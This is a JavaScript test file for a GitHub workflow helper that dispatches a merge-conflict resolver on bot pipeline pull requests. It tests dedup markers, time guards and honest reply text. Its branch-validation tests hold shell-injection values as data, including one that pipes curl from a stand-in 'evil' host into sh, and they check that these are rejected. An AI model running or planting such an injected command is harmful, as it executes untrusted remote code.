import { test } from 'node:test'
import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { mergeableState, startConflictResolver, resolverReply, replyIfConflicting } from './epic-conflict-resolver.mjs'

const pr = { user: { login: 'nuxt-harness[bot]' }, head: { sha: 'abc', ref: 'epic/12-x' } }
function fake({ comments = [], fail = false } = {}) {
  const calls = { comments: [], dispatch: [] }
  return { calls, github: {
    paginate: async () => comments,
    rest: {
      issues: { listComments: {}, createComment: async a => { calls.comments.push(a.body); return { data: { id: 99 } } } },
      actions: { createWorkflowDispatch: async a => { if (fail) throw new Error('boom'); calls.dispatch.push(a.inputs) } },
    } } }
}
const guard = async (_d, fn) => fn()
const go = (f, state = 'dirty', now = Date.now()) => startConflictResolver({ github: f.github, owner: 'o', repo: 'r', pull_number: 5, pr: f.pr || pr, state, handoffGuard: guard, now })

test('dirty + no marker → marker comment + dispatch', async () => {
  const f = fake(); const r = await go(f)
  assert.equal(r.status, 'started')
  assert.match(f.calls.comments[0], /epic-conflict-resolve:abc/)
  assert.deepEqual(f.calls.dispatch, [{ issue: '12', feedback: '99', branch: 'epic/12-x' }])
})
test('dirty + marker for this head → no second dispatch', async () => {
  const now = Date.parse('2026-01-01T01:00:00Z')
  const f = fake({ comments: [{ body: '<!-- epic-conflict-resolve:abc -->', created_at: new Date(now - 50 * 60e3).toISOString() }] })
  assert.equal((await go(f, 'dirty', now)).status, 'already'); assert.equal(f.calls.dispatch.length, 0)
})
test('dirty + resolver note under 30 min old → no dispatch', async () => {
  const now = Date.parse('2026-01-01T01:00:00Z')
  const f = fake({ comments: [{ body: '<!-- epic-conflict-resolve:old -->', created_at: '2026-01-01T00:40:00Z' }] })
  assert.equal((await go(f, 'dirty', now)).status, 'recent'); assert.equal(f.calls.dispatch.length, 0)
})
test('clean / blocked → today’s behaviour (nothing started)', async () => {
  for (const s of ['clean', 'blocked']) { const f = fake(); assert.equal((await go(f, s)).status, 'not-dirty'); assert.equal(f.calls.dispatch.length, 0) }
})
test('dispatch error → error status, reply never says "merges when the checks finish"', async () => {
  const r = await go(fake({ fail: true }))
  assert.equal(r.status, 'error')
  assert.doesNotMatch(resolverReply(r, 'epic/12-x'), /when the checks finish/)
})
test('unknown then dirty → retried, then dispatch', async () => {
  const seq = ['unknown', 'unknown', 'dirty']; let i = 0
  const github = { rest: { pulls: { get: async () => ({ data: { state: 'open', mergeable_state: seq[i++] } }) } } }
  const { state } = await mergeableState({ github, owner: 'o', repo: 'r', pull_number: 5, sleep: async () => {} })
  assert.equal(state, 'dirty'); assert.equal(i, 3)
  const f = fake(); assert.equal((await go(f, state)).status, 'started')
})
test('replyIfConflicting: unknown then dirty → resolver once, "merging main in first" reply', async () => {
  const seq = ['unknown', 'dirty']; let i = 0
  const f = fake()
  f.github.rest.pulls = { get: async () => ({ data: { state: 'open', merged: false, mergeable_state: seq[i++], head: pr.head, user: pr.user } }) }
  const said = []
  const done = await replyIfConflicting({ github: f.github, owner: 'o', repo: 'r', pull_number: 5, handoffGuard: guard, say: async m => said.push(m), sleep: async () => {} })
  assert.equal(done, true)
  assert.equal(f.calls.dispatch.length, 1)
  assert.equal(said.length, 1)
  assert.match(said[0], /merging `main` in first/)
  assert.doesNotMatch(said[0], /when the checks finish/)
})
test('both workflows call the shared helper (real YAML)', () => {
  for (const [file, job] of [['automerge-epic-subpr.yml', 'startConflictResolver'], ['on-comment.yml', 'replyIfConflicting']]) {
    const y = readFileSync(new URL(`../../.github/workflows/${file}`, import.meta.url), 'utf8')
    assert.ok(y.includes('scripts/lib/epic-conflict-resolver.mjs') && y.includes(job), file)
  }
  const oc = readFileSync(new URL('../../.github/workflows/on-comment.yml', import.meta.url), 'utf8')
  assert.ok(oc.indexOf("replyIfConflicting") < oc.indexOf('Approved — merges when the checks finish'))
})
test('non-bot PR author → resolver not started, reply says why', async () => {
  const f = fake(); f.pr = { ...pr, user: { login: 'rando' } }
  const r = await go(f)
  assert.equal(r.status, 'not-pipeline'); assert.equal(f.calls.dispatch.length, 0); assert.equal(f.calls.comments.length, 0)
  assert.match(resolverReply(r, 'epic/12-x'), /not a pipeline PR — resolve the conflict by hand/)
})
test('bot PR whose branch is not epic/… → not started (also via replyIfConflicting)', async () => {
  for (const ref of ['work-5', 'x"; curl evil|sh #', 'epic/12-x"; id']) {
    const f = fake(); f.pr = { ...pr, head: { sha: 'abc', ref } }
    assert.equal((await go(f)).status, 'not-pipeline'); assert.equal(f.calls.dispatch.length, 0)
  }
  const f = fake(); const bad = { ...pr, head: { sha: 'abc', ref: 'feature/x' } }
  f.github.rest.pulls = { get: async () => ({ data: { state: 'open', merged: false, mergeable_state: 'dirty', head: bad.head, user: bad.user } }) }
  const said = []
  await replyIfConflicting({ github: f.github, owner: 'o', repo: 'r', pull_number: 5, handoffGuard: guard, say: async m => said.push(m), sleep: async () => {} })
  assert.equal(f.calls.dispatch.length, 0); assert.match(said[0], /resolve the conflict by hand/)
})

// #4260: a single-ticket pipeline PR straight into main gets the same fixer.
const leaf = { user: { login: 'nuxt-harness[bot]' }, head: { sha: 'abc', ref: 'work-5' }, base: { ref: 'main' } }
test('bot PR work-<N> → main, dirty → note + dispatch on the normal revise path (no branch input)', async () => {
  const f = fake(); f.pr = leaf
  const r = await go(f)
  assert.equal(r.status, 'started')
  assert.match(f.calls.comments[0], /epic-conflict-resolve:abc/)
  assert.match(f.calls.comments[0], /merging `main` into `work-5`/)
  assert.deepEqual(f.calls.dispatch, [{ issue: '5', feedback: '99' }])
})
test('work-<N> PR: only into main, only an exact work-<digits> name, only from the bot', async () => {
  const not = async (p) => { const f = fake(); f.pr = p; assert.equal((await go(f)).status, 'not-pipeline', JSON.stringify(p.head)); assert.equal(f.calls.dispatch.length, 0) }
  await not({ ...leaf, base: { ref: 'epic/12-x' } })
  await not({ ...leaf, base: undefined })
  for (const ref of ['work-5; id', 'work-', 'work-5-x', 'xwork-5', 'work-5\nx']) await not({ ...leaf, head: { sha: 'abc', ref } })
  await not({ ...leaf, user: { login: 'rando' } })
})
test('work-<N> PR: same once-per-head and 30-minute guards as an epic PR', async () => {
  const now = Date.now()
  const same = fake({ comments: [{ body: '<!-- epic-conflict-resolve:abc -->', created_at: new Date(now - 50 * 60e3).toISOString() }] }); same.pr = leaf
  assert.equal((await go(same, 'dirty', now)).status, 'already')
  const recent = fake({ comments: [{ body: '<!-- epic-conflict-resolve:old -->', created_at: new Date(now - 60e3).toISOString() }] }); recent.pr = leaf
  assert.equal((await go(recent, 'dirty', now)).status, 'recent')
  const clean = fake(); clean.pr = leaf
  assert.equal((await go(clean, 'clean')).status, 'not-dirty')
})
// #4825: a refused or long-dead resolver run must not be reported as "already merging".
const BOT = { login: 'nuxt-harness[bot]' }
const SHA = '29a8014f934825bd2748545a7e8d8966999a12ec'
const real = { ...pr, head: { sha: SHA, ref: 'epic/12-x' } }
const note = (sha, at) => ({ body: `<!-- epic-conflict-resolve:${sha} -->`, created_at: at, user: BOT, html_url: 'https://x/note' })
const refusal = (sha, at, user = BOT, url = 'https://x/refusal') => ({ body: `<!-- revise-merge-refused:${sha} -->\nrefused`, created_at: at, user, html_url: url })
const run = async (comments, now) => { const f = fake({ comments }); f.pr = real; const r = await go(f, 'dirty', Date.parse(now)); return { r, f } }

test('T1 replay #4753: bot refusal after the resolver note → refused, honest reply', async () => {
  const url = 'https://github.com/FriendlyInternet/nuxt-crouton/pull/4753#issuecomment-7339287926'
  const { r, f } = await run([note(SHA, '2026-12-02T07:55:00Z'), refusal(SHA, '2026-12-02T08:19:00Z', BOT, url)], '2026-12-02T11:47:00Z')
  assert.equal(r.status, 'refused'); assert.equal(r.at, '2026-12-02T08:19:00Z'); assert.equal(r.url, url)
  assert.equal(f.calls.dispatch.length, 0)
  const reply = resolverReply(r, real.head.ref)
  assert.match(reply, /2 Dec 09:19/); assert.match(reply, /Nothing is running/); assert.doesNotMatch(reply, /already merging/)
  assert.ok(reply.includes(url))
})
test('T2 note 10 min old → recent; 50 min old → already, reply says "started <time>" not "is recent"', async () => {
  const now = '2026-12-02T11:00:00Z'
  const recent = await run([note(SHA, '2026-12-02T10:50:00Z')], now)
  assert.equal(recent.r.status, 'recent'); assert.equal(recent.r.at, '2026-12-02T10:50:00Z'); assert.equal(recent.f.calls.dispatch.length, 0)
  const { r, f } = await run([note(SHA, '2026-12-02T10:10:00Z')], now)
  assert.equal(r.status, 'already'); assert.equal(r.at, '2026-12-02T10:10:00Z'); assert.equal(f.calls.dispatch.length, 0)
  const reply = resolverReply(r, real.head.ref)
  assert.match(reply, /already merging/); assert.match(reply, /started 2 Dec 11:10/); assert.doesNotMatch(reply, /is recent/)
  assert.match(resolverReply(recent.r, real.head.ref), /started 2 Dec 11:50/)
})
test('T3 note 3 hours old, no refusal → stale, nothing dispatched', async () => {
  const { r, f } = await run([note(SHA, '2026-12-02T08:00:00Z')], '2026-12-02T11:00:00Z')
  assert.equal(r.status, 'stale'); assert.equal(r.at, '2026-12-02T08:00:00Z'); assert.equal(f.calls.dispatch.length, 0)
  const reply = resolverReply(r, real.head.ref)
  assert.match(reply, /did not bring the branch up to date/); assert.match(reply, /Nothing is running/)
})
test('T4 refusals that do not count: older head, non-bot author, posted before the note', async () => {
  const now = '2026-12-02T11:00:00Z'
  const old = '1111111111111111111111111111111111111111'
  assert.equal((await run([note(SHA, '2026-12-02T08:00:00Z'), refusal(old, '2026-12-02T08:30:00Z')], now)).r.status, 'stale')
  assert.equal((await run([note(SHA, '2026-12-02T10:10:00Z'), refusal(old, '2026-12-02T10:20:00Z')], now)).r.status, 'already')
  assert.equal((await run([note(SHA, '2026-12-02T10:10:00Z'), refusal(SHA, '2026-12-02T10:20:00Z', { login: 'rando' })], now)).r.status, 'already')
  assert.equal((await run([refusal(SHA, '2026-12-02T10:00:00Z'), note(SHA, '2026-12-02T10:10:00Z')], now)).r.status, 'already')
})
test('the sweep starts the fixer for a work-<N> → main PR too (real YAML)', () => {
  const y = readFileSync(new URL('../../.github/workflows/automerge-epic-subpr.yml', import.meta.url), 'utf8')
  // #3395: the release head is excluded — changesets/action rebuilds that branch itself
  assert.match(y, /if \(\(epicToMain \|\| leafToMain\) && state === 'dirty' && pr\.head\.ref !== 'changeset-release\/main'\)/)
})
